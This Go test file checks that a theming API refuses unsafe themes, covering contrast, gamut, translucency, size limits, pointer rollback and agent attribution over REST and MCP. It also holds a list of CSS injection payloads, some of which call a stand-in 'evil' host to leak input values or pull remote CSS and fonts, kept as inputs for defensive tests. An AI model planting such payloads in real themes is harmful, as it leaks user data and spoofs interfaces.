// Copyright 2026 Agentum Cloud, LLC
// SPDX-License-Identifier: Apache-2.0

package ui_test

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/modelcontextprotocol/go-sdk/mcp"

	"github.com/agentum-cloud/z0"
	"github.com/agentum-cloud/z0/contrib/ui"
	"github.com/agentum-cloud/z0/contrib/ui/theme"
	"github.com/agentum-cloud/z0/pgtest"
)

const aud = "https://api.test"

// held is the scope of the shipped rows and every name of the two resources: a token that holds a name of the catalogue is checked, so a
// caller that writes the themes holds the scope of each write.
var held = func() []string {
	names, err := z0.Scopes([]z0.Interface{ui.UITheme{}, ui.UIAppearance{}})
	if err != nil {
		panic(err)
	}
	return append(names, ui.Scope)
}()

// verify knows five callers: a person and an agent that hold the scope of the shipped rows, a person without it, a service with it, and
// nobody else.
func verify(_ context.Context, tok string) (z0.Principal, error) {
	p := z0.Principal{Actor: "ann", Audience: []string{aud, aud + "/mcp"}, Scopes: held}
	switch tok {
	case "person":
		p.Kind = z0.KindPerson
	case "agent":
		p.Kind, p.Via = z0.KindAgent, "key-1"
	case "longagent": // an agent whose name is longer than the field of the pointer: 300 two-byte runes
		p.Kind, p.Via = z0.KindAgent, strings.Repeat("é", 300)
	case "plain":
		p.Kind, p.Scopes = z0.KindPerson, nil
	case "service":
		p.Kind = z0.KindService
	default:
		return z0.Principal{}, z0.ErrInvalidToken
	}
	return p, nil
}

// events is what the handler of the outbox heard.
type events struct {
	mu   sync.Mutex
	list []z0.Event
}

func (e *events) add(ev z0.Event) {
	e.mu.Lock()
	defer e.mu.Unlock()
	e.list = append(e.list, ev)
}

func (e *events) find(resource, op string) (z0.Event, bool) {
	e.mu.Lock()
	defer e.mu.Unlock()
	for _, ev := range e.list {
		if ev.Resource == resource && string(ev.Op) == op {
			return ev, true
		}
	}
	return z0.Event{}, false
}

// env is an application with the two resources, the shipped rows, a verifier and a handler that records what the outbox hears.
type env struct {
	t     *testing.T
	app   *z0.App
	srv   *httptest.Server
	heard *events
}

// stores is the one store every test runs on (a one-element loop).
var stores = []string{"postgres"}

func each(t *testing.T, f func(t *testing.T, e *env)) {
	for _, store := range stores {
		t.Run(store, func(t *testing.T) { f(t, newEnv(t, store)) })
	}
}

func newEnv(t *testing.T, store string) *env { return newEnvWith(t, store, ui.UITheme{}) }

// newEnvWith is newEnv for an application whose theme type carries its own Base.
func newEnvWith(t *testing.T, store string, th ui.UITheme) *env {
	t.Helper()
	heard := &events{}
	u, err := ui.New([]z0.Interface{th}, ui.WithThemes(), ui.WithSession(z0.Session{Cookie: "__Host-z0_session", Verify: verify, Login: "/login"}))
	if err != nil {
		t.Fatal(err)
	}
	opts := []z0.Option{
		u.Plugin(), withPublic(http.NotFoundHandler(), "/login"),
		z0.WithAuth(aud, verify, "https://idp.test"),
		withHandler(z0.Handler{
			Name: "spy", Resources: []string{"ui_theme", "ui_appearance"},

			Match: func(_ context.Context, r z0.Request) []string {
				return []string{"kind:" + string(r.Kind), "via:" + r.Via}
			},
			Func: func(_ context.Context, _ http.Handler, ev z0.Event) error { heard.add(ev); return nil },
		}),
	}
	newPG(t)
	app, err := z0.New(nil, opts...)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(app.Close)
	srv := httptest.NewServer(app)
	t.Cleanup(srv.Close)
	return &env{t: t, app: app, srv: srv, heard: heard}
}

// newPG makes a database of its own with the tables z0 prints for the two resources (testdata/schema.sql: `ddl` of an app whose schemas
// are ui.UITheme and ui.UIAppearance; testdata/menu_schema.sql adds the four rows of the menu tests) and points DATABASE_URL at it. With no
// PostgreSQL it fails.
func newPG(t *testing.T, schemaFile ...string) {
	t.Helper()
	file := "testdata/schema.sql"
	if len(schemaFile) > 0 {
		file = schemaFile[0]
	}
	schema, err := os.ReadFile(file)
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("DATABASE_URL", pgtest.FromDDL(t, string(schema))) //testhygiene:ok the app opens this database by DATABASE_URL, as the other modules' tests do
}

// call sends one request and returns the status, the body and the headers.
func (e *env) call(method, path, tok string, body any, match string) (int, string, http.Header) {
	e.t.Helper()
	if method == "DELETE" && match == "" { // a delete names the version it removes: read it as a person who may
		_, _, h := e.call("GET", path, "person", nil, "")
		match = h.Get("ETag")
	}
	var rd io.Reader
	if body != nil {
		b, err := json.Marshal(body)
		if err != nil {
			e.t.Fatal(err)
		}
		rd = strings.NewReader(string(b))
	}
	req, err := http.NewRequest(method, e.srv.URL+path, rd)
	if err != nil {
		e.t.Fatal(err)
	}
	if tok != "" {
		req.Header.Set("Authorization", "Bearer "+tok)
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	if match != "" {
		req.Header.Set("If-Match", match)
	}
	req.Host = "localhost"
	res, err := http.DefaultClient.Do(req)
	if err != nil {
		e.t.Fatal(err)
	}
	defer func() { _ = res.Body.Close() }()
	b, _ := io.ReadAll(res.Body)
	return res.StatusCode, string(b), res.Header
}

// save creates a theme as tok and returns its status, body and id.
func (e *env) save(tok, name string, tokens any) (int, string, string) {
	e.t.Helper()
	code, body, _ := e.call("POST", "/ui_themes", tok, map[string]any{"name": name, "tokens": tokens}, "")
	var rec struct{ ID string }
	_ = json.Unmarshal([]byte(body), &rec)
	return code, body, rec.ID
}

// mustSave saves a theme that must be accepted.
func (e *env) mustSave(tok, name string, tokens any) string {
	e.t.Helper()
	code, body, id := e.save(tok, name, tokens)
	if code != 201 || id == "" {
		e.t.Fatalf("save %s: %d %s", name, code, body)
	}
	return id
}

func (e *env) count(path string) int {
	e.t.Helper()
	code, body, _ := e.call("GET", path, "person", nil, "")
	var page struct {
		Items []json.RawMessage `json:"items"`
	}
	if code != 200 || json.Unmarshal([]byte(body), &page) != nil {
		e.t.Fatalf("list %s: %d %s", path, code, body)
	}
	return len(page.Items)
}

// bearer adds a token to every request of an MCP client.
type bearer struct{ tok string }

func (b bearer) RoundTrip(r *http.Request) (*http.Response, error) {
	r = r.Clone(r.Context())
	r.Header.Set("Authorization", "Bearer "+b.tok)
	r.Host = "localhost"
	return http.DefaultTransport.RoundTrip(r)
}

// mcpCreate creates a record through /mcp as tok: the entry, the link of the collection, then the create control.
func (e *env) mcpCreate(tok, suffix string, input map[string]any) (string, bool) {
	e.t.Helper()
	ctx, cancel := context.WithTimeout(context.Background(), time.Minute)
	defer cancel()
	cs, err := mcp.NewClient(&mcp.Implementation{Name: "t", Version: "0"}, nil).Connect(ctx,
		&mcp.StreamableClientTransport{Endpoint: e.srv.URL + "/mcp", HTTPClient: &http.Client{Transport: bearer{tok}}}, nil)
	if err != nil {
		e.t.Fatal(err)
	}
	defer func() { _ = cs.Close() }()
	call := func(name string, args map[string]any) (string, bool) {
		res, err := cs.CallTool(ctx, &mcp.CallToolParams{Name: name, Arguments: args})
		if err != nil {
			e.t.Fatalf("%s %v: %v", name, args, err)
		}
		return res.Content[0].(*mcp.TextContent).Text, res.IsError
	}
	entry, isErr := call("open", nil)
	if isErr {
		e.t.Fatalf("the entry: %s", entry)
	}
	var doc struct {
		Document struct {
			Links map[string]json.RawMessage `json:"_links"`
		}
	}
	if err := json.Unmarshal([]byte(entry), &doc); err != nil {
		e.t.Fatal(err)
	}
	href := ""
	for _, raw := range doc.Document.Links {
		var one struct{ Href string }
		var many []struct{ Href string }
		if json.Unmarshal(raw, &one) == nil && strings.HasSuffix(one.Href, suffix) {
			href = one.Href
		}
		if json.Unmarshal(raw, &many) == nil {
			for _, m := range many {
				if strings.HasSuffix(m.Href, suffix) {
					href = m.Href
				}
			}
		}
	}
	if href == "" {
		e.t.Fatalf("no %s link in the entry: %s", suffix, entry)
	}
	return call("run", map[string]any{"href": href, "control": "create", "input": input})
}

// The five forms of CSS injection, and the one that ends a declaration; the same values the unit tests of the grammar use, now through the API.
var injections = []string{
	`};input[value^="s"]{background-image:url(http://evil/leak-s)}`,
	`};@import url(http://evil/x.css)`,
	`};@font-face{src:url(http://evil/f.woff2)}body{font-family:Evil}`,
	`};.danger{display:none}#prod{visibility:hidden}main::before{content:"x"}`,
	`oklch(0.5 0.1 250) /*`,
	`oklch(0.5 0.1 250);} .danger{display:none} main::before{content:"x"}`,
}

// hostile is a theme with the injection in a colour, a length and a font.
func hostile(v string) map[string]any {
	return map[string]any{"light": map[string]any{"primary": v}, "shared": map[string]any{"radius": v, "font-sans": v}}
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestTheInjectionsAreRefusedByTheAPIAndByMCP(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		for i, v := range injections {
			for _, tok := range []string{"person", "agent"} {
				code, body, _ := e.save(tok, "evil", hostile(v))
				if code != 422 || !strings.Contains(body, "hook_refused") || !strings.Contains(body, "/tokens/light/primary") || !strings.Contains(body, "/tokens/shared/radius") {
					t.Errorf("form %d as %s over REST: %d %s", i+1, tok, code, body)
				}
			}
			text, _ := e.mcpCreate("person", "/ui_themes", map[string]any{"name": "evil", "tokens": hostile(v)})
			if strings.Contains(text, `"status":201`) || !strings.Contains(text, "hook_refused") {
				t.Errorf("form %d over MCP: %s", i+1, text)
			}
		}
		if n := e.count("/ui_themes"); n != 0 {
			t.Errorf("%d themes are stored after the injections", n)
		}
	})
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestAThemeUnderTheFloorIsRefusedWithTheReasonOnTheMergedResult(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		// the same colour for text and ground
		code, body, _ := e.save("person", "blank", map[string]any{"light": map[string]any{"foreground": "#ffffff", "background": "#ffffff"}})
		if code != 422 || !strings.Contains(body, "below_floor") || !strings.Contains(body, "light mode: foreground on background is 1.00:1") {
			t.Errorf("same colour: %d %s", code, body)
		}
		// only the ground changes: the text of the default is read on the merge, not on what is stored
		code, body, _ = e.save("person", "black", map[string]any{"light": map[string]any{"background": "#000000"}})
		if code != 422 || !strings.Contains(body, "below_floor") || !strings.Contains(body, "foreground on background") {
			t.Errorf("only the ground: %d %s", code, body)
		}
		// an invisible danger button and focus ring
		code, body, _ = e.save("person", "ghost", map[string]any{"dark": map[string]any{"destructive": "#080f17", "ring": "#080f17"}})
		if code != 422 || !strings.Contains(body, "destructive on background") || !strings.Contains(body, "ring on background") {
			t.Errorf("danger and ring: %d %s", code, body)
		}
		if n := e.count("/ui_themes"); n != 0 {
			t.Errorf("%d themes are stored", n)
		}
	})
}

// A translucent ground hides what lies over it from the contrast floor: the text reads as black on white while the page shows the text on
// whatever is under the surface. The bodies write the alpha in the four forms a colour has, and as the word.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestATranslucentGroundIsRefusedWhoeverSendsIt(t *testing.T) {
	bodies := map[string]map[string]any{
		"dark card":     {"dark": map[string]any{"card": "#ffffff00", "card-foreground": "#000000"}},
		"light popover": {"light": map[string]any{"popover": "rgb(0 0 0 / 0.02)", "popover-foreground": "#ffffff"}},
		"light card":    {"light": map[string]any{"card": "#00000000", "card-foreground": "#ffffff"}},
		"dark popover":  {"dark": map[string]any{"popover": "rgb(255 255 255 / 0)", "popover-foreground": "#000000"}},
		"the word":      {"light": map[string]any{"card": "transparent", "card-foreground": "#ffffff"}},
		"the page":      {"dark": map[string]any{"background": "#0000000a"}},
	}
	each(t, func(t *testing.T, e *env) {
		for name, tokens := range bodies {
			for _, tok := range []string{"agent", "person"} {
				code, body, _ := e.save(tok, name, tokens)
				if code != 422 || !strings.Contains(body, "hook_refused") || !strings.Contains(body, "invalid_token") {
					t.Errorf("%s as %s: %d %s", name, tok, code, body)
				}
			}
		}
		// what is no ground keeps its alpha
		if code, body, _ := e.save("agent", "soft", map[string]any{"light": map[string]any{"border": "rgb(0 0 0 / 0.1)", "chart-1": "#3b82f680", "shadow-color": "transparent"}}); code != 201 {
			t.Errorf("a translucent border, chart and shadow: %d %s", code, body)
		}
		if n := e.count("/ui_themes"); n != 1 {
			t.Errorf("%d themes are stored, want the one that is opaque where it must be", n)
		}
	})
}

// An oklch colour outside the sRGB gamut is measured clipped and drawn by a browser with less chroma, so the floor would read another colour
// than the page shows: pale pink text on white measured 4.0:1 and is 1.35:1 on screen.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestAnOklchOutsideTheGamutIsRefused(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		for _, tok := range []string{"agent", "person"} {
			for _, v := range []string{"oklch(0.9 0.4 30)", "oklch(0.85 0.4 330)"} {
				code, body, _ := e.save(tok, "pale", map[string]any{"light": map[string]any{"foreground": v}})
				if code != 422 || !strings.Contains(body, "/tokens/light/foreground") || !strings.Contains(body, "gamut") {
					t.Errorf("%s as %s: %d %s", v, tok, code, body)
				}
			}
		}
		// the red of shadcn lies a hair outside the gamut and is accepted
		if code, body, _ := e.save("agent", "shadcn red", map[string]any{"light": map[string]any{"destructive": "oklch(0.577 0.245 27.325)"}}); code != 201 {
			t.Errorf("shadcn red: %d %s", code, body)
		}
	})
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestAWarningUnderAAIsWrittenToTheRecordAndNoClientSetsIt(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		// grey text on the default ground: readable (over 3:1), under AA (4.5:1)
		code, body, id := e.save("person", "grey", map[string]any{"light": map[string]any{"foreground": "#777777"}})
		if code != 201 {
			t.Fatalf("save: %d %s", code, body)
		}
		var rec struct {
			Warnings []struct {
				Mode, Token, On string
				Ratio, Need     json.Number
			}
			Tokens map[string]map[string]string
		}
		if err := json.Unmarshal([]byte(body), &rec); err != nil {
			t.Fatal(err)
		}
		found := false
		for _, w := range rec.Warnings {
			if w.Mode == "light" && w.Token == "foreground" && w.On == "background" && w.Need.String() == "4.50" {
				found = true
			}
		}
		if !found || rec.Tokens["light"]["foreground"] != "#777777" {
			t.Errorf("warnings %+v, tokens %v", rec.Warnings, rec.Tokens)
		}
		// read back, the warning is the stored one
		if _, got, _ := e.call("GET", "/ui_themes/"+id, "person", nil, ""); !strings.Contains(got, `"warnings":[{`) {
			t.Errorf("read back: %s", got)
		}
		// a theme with none says so, with an empty list
		_, clean, _ := e.save("person", "same", map[string]any{})
		if !strings.Contains(clean, `"warnings":[]`) {
			t.Errorf("a theme that changes nothing: %s", clean)
		}
		// the field the module keeps is not the client's
		if c, b, _ := e.call("POST", "/ui_themes", "person", map[string]any{"name": "x", "tokens": map[string]any{}, "warnings": []any{}}, ""); c != 400 {
			t.Errorf("a body that names warnings: %d %s", c, b)
		}
		// the kind core stamps is not the client's either: a person who names `agent` is recorded as a person
		if c, b, _ := e.call("POST", "/ui_themes", "person", map[string]any{"name": "x", "tokens": map[string]any{}, "created_kind": "agent"}, ""); c != 201 || !strings.Contains(b, `"created_kind":"person"`) {
			t.Errorf("a body that names created_kind: %d %s", c, b)
		}
	})
}

// Three themes of the shape the community themes of shadcn have (hex values, oklch values with an alpha, the old comma form of hsl and a
// bare triple for the shadow colour, a stack of the Design System's own fonts), written for this test.
var communityLike = map[string]map[string]any{
	"hex": {
		"light":  map[string]any{"background": "#ffffff", "foreground": "#333333", "primary": "#3b82f6", "primary-foreground": "#ffffff", "ring": "#3b82f6", "sidebar-primary": "#3b82f6"},
		"dark":   map[string]any{"background": "#171717", "foreground": "#e5e5e5", "primary": "#3b82f6", "primary-foreground": "#ffffff", "ring": "#3b82f6"},
		"shared": map[string]any{"radius": "0.375rem", "font-sans": "Inter, ui-sans-serif, system-ui, sans-serif", "font-mono": "JetBrains Mono, ui-monospace, monospace"},
	},
	"oklch": {
		"light":  map[string]any{"background": "oklch(0.98 0.01 95)", "foreground": "oklch(0.3 0.02 60)", "primary": "oklch(0.55 0.15 40)", "primary-foreground": "oklch(1 0 0)", "border": "oklch(0.3 0.02 60 / 20%)"},
		"dark":   map[string]any{"background": "oklch(0.25 0.01 60)", "foreground": "oklch(0.9 0.01 60)", "primary": "oklch(0.7 0.14 40)", "primary-foreground": "oklch(0.2 0 0)"},
		"shared": map[string]any{"radius": "1rem", "letter-spacing": "0.01em"},
	},
	"hsl": {
		"light":  map[string]any{"background": "hsl(220, 14%, 96%)", "foreground": "hsl(220 14% 20%)", "primary": "hsl(142 60% 28%)", "primary-foreground": "hsl(0 0% 100%)", "shadow-color": "0 0 0"},
		"shared": map[string]any{"shadow-blur": "8px", "shadow-offset-y": "2px", "shadow-opacity": ".15", "radius": ".75rem"},
	},
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestThemesOfTheCommunityKindAreAcceptedAndAnsweredInTheirNormalForm(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		for name, tokens := range communityLike {
			code, body, _ := e.save("person", name, tokens)
			if code != 201 {
				t.Errorf("%s: %d %s", name, code, body)
			}
		}
		_, body, _ := e.save("person", "normal", map[string]any{"light": map[string]any{"shadow-color": "0 0 0"}, "shared": map[string]any{"radius": ".5rem"}})
		if !strings.Contains(body, `"shadow-color":"hsl(0 0% 0%)"`) || !strings.Contains(body, `"radius":"0.5rem"`) {
			t.Errorf("the normal form: %s", body)
		}
	})
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestTheShapeAndTheSizeOfTokensAreChecked(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		many := map[string]any{}
		for i := range 60 {
			many[fmt.Sprintf("chart-%d", i)] = "#ffffff"
		}
		for name, tokens := range map[string]any{
			"a group of another name":  map[string]any{"mid": map[string]any{"primary": "#fff"}},
			"a group that is a string": map[string]any{"light": "#fff"},
			"a value that is a number": map[string]any{"light": map[string]any{"primary": 12}},
			"too many tokens":          map[string]any{"light": many},
			"a key with a slash":       map[string]any{"light": map[string]any{"a/b~c": "#fff"}},
			"too large":                map[string]any{"shared": map[string]any{"font-sans": strings.Repeat("Inter, ", 3000) + "serif"}},
		} {
			if code, body, _ := e.save("person", name, tokens); code != 422 || !strings.Contains(body, "hook_refused") {
				t.Errorf("%s: %d %s", name, code, body)
			}
		}
		if code, body, _ := e.call("POST", "/ui_themes", "person", map[string]any{"name": "x", "tokens": []any{}}, ""); code != 422 {
			t.Errorf("tokens that is a list: %d %s", code, body)
		}
	})
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestThePointerRollsBackResetsAndKeepsTheThemeInUse(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		a := e.mustSave("person", "a", communityLike["hex"])
		b := e.mustSave("person", "b", communityLike["oklch"])
		code, body, hdr := e.call("POST", "/ui_appearances", "person", map[string]any{"theme_id": a}, "")
		if code != 201 {
			t.Fatalf("point at a: %d %s", code, body)
		}
		var ptr struct{ ID string }
		_ = json.Unmarshal([]byte(body), &ptr)
		_ = hdr
		// one pointer for the application
		if code, body, _ := e.call("POST", "/ui_appearances", "person", map[string]any{"theme_id": b}, ""); code != 409 {
			t.Errorf("a second pointer: %d %s", code, body)
		}
		patch := func(to string) int {
			_, _, h := e.call("GET", "/ui_appearances/"+ptr.ID, "person", nil, "")
			c, b, _ := e.call("PATCH", "/ui_appearances/"+ptr.ID, "person", map[string]any{"theme_id": to}, h.Get("ETag"))
			if c != 200 {
				t.Logf("patch to %s: %d %s", to, c, b)
			}
			return c
		}
		if c := patch(b); c != 200 {
			t.Fatalf("point at b: %d", c)
		}
		if c := patch(a); c != 200 { // the rollback
			t.Fatalf("roll back to a: %d", c)
		}
		// without the version of the pointer, a write is refused
		if c, _, _ := e.call("PATCH", "/ui_appearances/"+ptr.ID, "person", map[string]any{"theme_id": b}, ""); c != 428 {
			t.Errorf("a patch with no If-Match: %d", c)
		}
		// the theme in force cannot be deleted; the other can
		if c, body, _ := e.call("DELETE", "/ui_themes/"+a, "person", nil, ""); c != 409 || !strings.Contains(body, "referenced") {
			t.Errorf("delete the theme in force: %d %s", c, body)
		}
		if c, body, _ := e.call("DELETE", "/ui_themes/"+b, "person", nil, ""); c != 204 {
			t.Errorf("delete the theme not in force: %d %s", c, body)
		}
		// a pointer to a theme that is gone
		if c, body, _ := e.call("PATCH", "/ui_appearances/"+ptr.ID, "person", map[string]any{"theme_id": b}, mustTag(e, ptr.ID)); c != 400 || !strings.Contains(body, "unknown_reference") {
			t.Errorf("point at a deleted theme: %d %s", c, body)
		}
		if _, body, _ := e.call("GET", "/ui_appearances/"+ptr.ID, "person", nil, ""); !strings.Contains(body, `"theme_id":"`+a+`"`) {
			t.Errorf("the pointer moved to a deleted theme: %s", body)
		}
		// reset: delete the pointer; then the theme can go and a new pointer can be made
		if c, body, _ := e.call("DELETE", "/ui_appearances/"+ptr.ID, "person", nil, mustTag(e, ptr.ID)); c != 204 {
			t.Fatalf("reset: %d %s", c, body)
		}
		if n := e.count("/ui_appearances"); n != 0 {
			t.Errorf("%d pointers after the reset", n)
		}
		if c, body, _ := e.call("DELETE", "/ui_themes/"+a, "person", nil, ""); c != 204 {
			t.Errorf("delete the theme no pointer names: %d %s", c, body)
		}
		c := e.mustSave("person", "c", map[string]any{})
		if code, body, _ := e.call("POST", "/ui_appearances", "person", map[string]any{"theme_id": c}, ""); code != 201 {
			t.Errorf("a new pointer after the reset: %d %s", code, body)
		}
	})
}

func mustTag(e *env, id string) string {
	_, _, h := e.call("GET", "/ui_appearances/"+id, "person", nil, "")
	return h.Get("ETag")
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestAnAgentSavesAThemeAndPointsAtItUnderTheSameGuardsAndTheKindIsRecorded(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		id := e.mustSave("agent", "by the agent", communityLike["hex"])
		_, body, _ := e.call("GET", "/ui_themes/"+id, "person", nil, "")
		if !strings.Contains(body, `"created_kind":"agent"`) || !strings.Contains(body, `"created_via":"key-1"`) {
			t.Errorf("the record does not say who: %s", body)
		}
		// the outbox row: the actor, and the kind and the agent as the handler's Match tags them
		var ev z0.Event
		for end := time.Now().Add(pgtest.Patience); time.Now().Before(end); time.Sleep(50 * time.Millisecond) {
			if got, ok := e.heard.find("ui_theme", "create"); ok {
				ev = got
				break
			}
		}
		if ev.RecordID != id || ev.Actor != "ann" || strings.Join(ev.Tags, ",") != "kind:agent,via:key-1" {
			t.Errorf("event %+v tags %v", ev, ev.Tags)
		}
		// the agent writes the pointer, the record says the kind
		code, body, _ := e.call("POST", "/ui_appearances", "agent", map[string]any{"theme_id": id}, "")
		if code != 201 || !strings.Contains(body, `"set_kind":"agent"`) || !strings.Contains(body, `"created_kind":"agent"`) || !strings.Contains(body, `"set_via":"key-1"`) {
			t.Errorf("the agent points: %d %s", code, body)
		}
		// a person moves the pointer: the kind of the last writer is the person's (the record keeps who created it)
		var ptr struct{ ID string }
		_ = json.Unmarshal([]byte(body), &ptr)
		other := e.mustSave("person", "other", map[string]any{})
		_, _, h := e.call("GET", "/ui_appearances/"+ptr.ID, "person", nil, "")
		if c, b, _ := e.call("PATCH", "/ui_appearances/"+ptr.ID, "person", map[string]any{"theme_id": other}, h.Get("ETag")); c != 200 || !strings.Contains(b, `"set_kind":"person"`) || !strings.Contains(b, `"created_kind":"agent"`) {
			t.Errorf("a person moves the pointer: %d %s", c, b)
		}
		// the person's own write says person, with no agent
		pid := e.mustSave("person", "by a person", map[string]any{})
		if _, b, _ := e.call("GET", "/ui_themes/"+pid, "person", nil, ""); !strings.Contains(b, `"created_kind":"person"`) || strings.Contains(b, `"created_via":"key`) {
			t.Errorf("the person's record: %s", b)
		}
		// the same guards: an agent's hostile theme and a theme under the floor are refused as a person's are
		if c, b, _ := e.save("agent", "evil", hostile(injections[3])); c != 422 {
			t.Errorf("hostile as an agent: %d %s", c, b)
		}
		if c, b, _ := e.save("agent", "blank", map[string]any{"light": map[string]any{"foreground": "#ffffff", "background": "#ffffff"}}); c != 422 {
			t.Errorf("blank as an agent: %d %s", c, b)
		}
	})
}

// The other doors of a write meet the same Hook and rows: a batch is all or nothing, never passes the limit of 50 live themes, and a restore
// route (404). Eight creates at once at 49 themes leave at most 50.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestABatchARestoreAndAConcurrentBurstMeetTheSameRows(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		op := func(name string, tokens any) map[string]any {
			return map[string]any{"resource": "ui_themes", "op": "create", "body": map[string]any{"name": name, "tokens": tokens}}
		}
		// a batch with one hostile theme makes none
		code, body, _ := e.call("POST", "/batch", "agent", map[string]any{"operations": []any{op("fine", map[string]any{}), op("evil", hostile(injections[0]))}}, "")
		if code < 400 || e.count("/ui_themes") != 0 {
			t.Errorf("a batch with a hostile theme: %d %s, %d themes stored", code, body, e.count("/ui_themes"))
		}
		// sixty creates in one batch do not pass 50
		var ops []any
		for i := range 60 {
			ops = append(ops, op(fmt.Sprintf("b%d", i), map[string]any{}))
		}
		code, body, _ = e.call("POST", "/batch", "agent", map[string]any{"operations": ops}, "")
		if n := e.count("/ui_themes?limit=100"); n > 50 {
			t.Errorf("a batch of 60 stored %d themes (%d %.200s)", n, code, body)
		}
		// a restore has no row
		id := e.mustSave("person", "gone", map[string]any{})
		if c, b, _ := e.call("DELETE", "/ui_themes/"+id, "person", nil, ""); c != 204 {
			t.Fatalf("delete: %d %s", c, b)
		}
		for _, tok := range []string{"agent", "person"} {
			// an immutable resource has no restore route
			if c, b, _ := e.call("POST", "/ui_themes/"+id+"/restore", tok, nil, ""); c != 404 || !strings.Contains(b, "no_such_path") {
				t.Errorf("a theme restore as %s: %d %s", tok, c, b)
			}
		}
	})
	each(t, func(t *testing.T, e *env) {
		for i := range 49 {
			e.mustSave("agent", fmt.Sprintf("t%d", i), map[string]any{})
		}
		var wg sync.WaitGroup
		for i := range 8 {
			wg.Add(1)
			go func() {
				defer wg.Done()
				e.save("agent", fmt.Sprintf("burst%d", i), map[string]any{})
			}()
		}
		wg.Wait()
		if n := e.count("/ui_themes?limit=100"); n > 50 {
			t.Errorf("%d themes after a burst at 49", n)
		}
	})
}

// An agent over MCP meets the same Hook as over REST: it saves a theme (201), is refused an injection and a translucent card, and writes
// the pointer, which records the kind.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestAnAgentOverMCPSavesAThemeAndPointsAtItUnderTheSameGuards(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		text, isErr := e.mcpCreate("agent", "/ui_themes", map[string]any{"name": "by mcp", "tokens": communityLike["hex"]})
		if isErr || !strings.Contains(text, `"status":201`) {
			t.Fatalf("the agent saves over MCP: %v %s", isErr, text)
		}
		m := regexp.MustCompile(`"id":"([0-9a-f-]{36})"`).FindStringSubmatch(text)
		if m == nil {
			t.Fatalf("no id in %s", text)
		}
		for name, tokens := range map[string]any{
			"injection": hostile(injections[0]),
			"card":      map[string]any{"dark": map[string]any{"card": "#ffffff00", "card-foreground": "#000000"}},
		} {
			if text, _ := e.mcpCreate("agent", "/ui_themes", map[string]any{"name": name, "tokens": tokens}); strings.Contains(text, `"status":201`) || !strings.Contains(text, "hook_refused") {
				t.Errorf("%s over MCP as an agent: %s", name, text)
			}
		}
		if n := e.count("/ui_themes"); n != 1 {
			t.Errorf("%d themes are stored, want the one that was accepted", n)
		}
		text, isErr = e.mcpCreate("agent", "/ui_appearances", map[string]any{"theme_id": m[1]})
		if isErr || !strings.Contains(text, `"status":201`) || !strings.Contains(text, `"set_kind":"agent"`) || !strings.Contains(text, `"set_via":"key-1"`) {
			t.Errorf("the agent points over MCP: %v %s", isErr, text)
		}
	})
}

// The shipped row that denies a create at 50 live themes is the application's: a theme is immutable, so an agent that loops would otherwise
// fill the store. A deleted theme counts no more.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestTheFiftyFirstThemeIsRefusedUntilOneIsDeleted(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		var first string
		for i := range 50 {
			id := e.mustSave("agent", fmt.Sprintf("t%d", i), map[string]any{})
			if i == 0 {
				first = id
			}
		}
		for _, tok := range []string{"agent", "person"} {
			if code, body, _ := e.save(tok, "one too many", map[string]any{}); code != 403 {
				t.Errorf("the 51st theme as %s: %d %s", tok, code, body)
			}
		}
		if n := e.count("/ui_themes?limit=100"); n != 50 {
			t.Errorf("%d themes are stored, want 50", n)
		}
		if c, b, _ := e.call("DELETE", "/ui_themes/"+first, "agent", nil, ""); c != 204 {
			t.Fatalf("delete: %d %s", c, b)
		}
		if code, body, _ := e.save("agent", "room again", map[string]any{}); code != 201 {
			t.Errorf("a create after a delete: %d %s", code, body)
		}
		// the deleted theme is still in the table and counts no more: 50 live themes, one deleted, and the next create is refused
		if code, body, _ := e.save("agent", "one too many again", map[string]any{}); code != 403 {
			t.Errorf("a create at 50 live themes and one deleted: %d %s", code, body)
		}
	})
}

// set_via holds 255 characters; the name of an agent may be longer. The pointer keeps the first 255 characters (a whole character is never
// cut), so a long name does not refuse the write.
//
//testhygiene:serial t.Setenv: the environment is the process's
func TestALongAgentNameIsCutAtARuneBoundaryAndTheWritesStillWork(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		id := e.mustSave("longagent", "by a long name", map[string]any{})
		code, body, _ := e.call("POST", "/ui_appearances", "longagent", map[string]any{"theme_id": id}, "")
		if code != 201 {
			t.Fatalf("the agent with the long name points: %d %s", code, body)
		}
		var ptr struct {
			SetVia string `json:"set_via"`
		}
		if err := json.Unmarshal([]byte(body), &ptr); err != nil {
			t.Fatal(err)
		}
		if want := strings.Repeat("é", 255); ptr.SetVia != want {
			t.Errorf("set_via is %d bytes, want the first 255 characters (510 bytes)", len(ptr.SetVia))
		}
	})
}

//testhygiene:serial t.Setenv: the environment is the process's
func TestWithoutTheRightTheRowsAreClosed(t *testing.T) {
	each(t, func(t *testing.T, e *env) {
		id := e.mustSave("person", "a", map[string]any{})
		body := map[string]any{"name": "x", "tokens": map[string]any{}}
		for _, c := range []struct {
			tok, method, path string
			body              any
			want              int
		}{
			{"plain", "POST", "/ui_themes", body, 403},
			{"service", "POST", "/ui_themes", body, 403},
